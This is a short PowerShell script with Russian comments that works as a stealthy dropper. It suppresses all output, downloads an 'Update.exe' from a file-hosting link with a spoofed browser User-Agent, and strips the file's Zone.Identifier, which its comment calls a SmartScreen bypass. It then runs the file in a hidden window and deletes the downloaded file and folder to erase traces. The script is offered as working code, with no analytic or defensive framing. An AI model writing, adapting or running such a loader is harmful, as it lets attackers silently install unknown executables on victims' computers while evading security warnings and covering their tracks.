# Полное подавление вывода и прогресса
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'
$VerbosePreference = 'SilentlyContinue'
$DebugPreference = 'SilentlyContinue'

# Настройки
$url       = 'https://download946.mediafire.com/xsqj1tfvxosgcFArxHxAYr48748dCiPY-On86RaFwU7Xfe-xl93d_08Zp6RdQsXw9SQiVFXGt24l1nHEumIkKSTva1l7bjRNJQC-A7ah2-UhGJfRRErHCNrES5aDLopqyj2XngRziGb9Qx2ELhEqVQP6mcqnJKOPW1Ear_rrPLzK0QwI/0flysfgz4vkex4e/Update.exe'
$tempDir   = Join-Path $env:TEMP ('upd_' + [guid]::NewGuid().ToString('N'))
$destFile  = Join-Path $tempDir 'Update.exe'

# 1. Создание временной папки (полностью тихо)
try {
    New-Item -ItemType Directory -Path $tempDir -Force | Out-Null
} catch {}

# 2. Скачивание через WebClient (без шума BITS)
try {
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
} catch {
    # Fallback на Invoke-WebRequest если WebClient упал
    try {
        iwr -Uri $url -OutFile $destFile -UseBasicParsing -Headers @{'User-Agent'='Mozilla/5.0'} | Out-Null
    } catch {}
}

# 3. Проверка существования файла перед запуском
if (Test-Path $destFile) {
    # Снятие Zone.Identifier (SmartScreen обход)
    Unblock-File -Path $destFile -ErrorAction SilentlyContinue
    
    # Запуск процесса полностью скрытно без окна консоли
    Start-Process -FilePath $destFile -WindowStyle Hidden -PassThru | Out-Null
    
    # Очистка следов скачивания после успешного запуска
    try {
        Remove-Item -Path $destFile -Force -ErrorAction SilentlyContinue
        Remove-Item -Path $tempDir -Recurse -Force -ErrorAction SilentlyContinue
    } catch {}
}
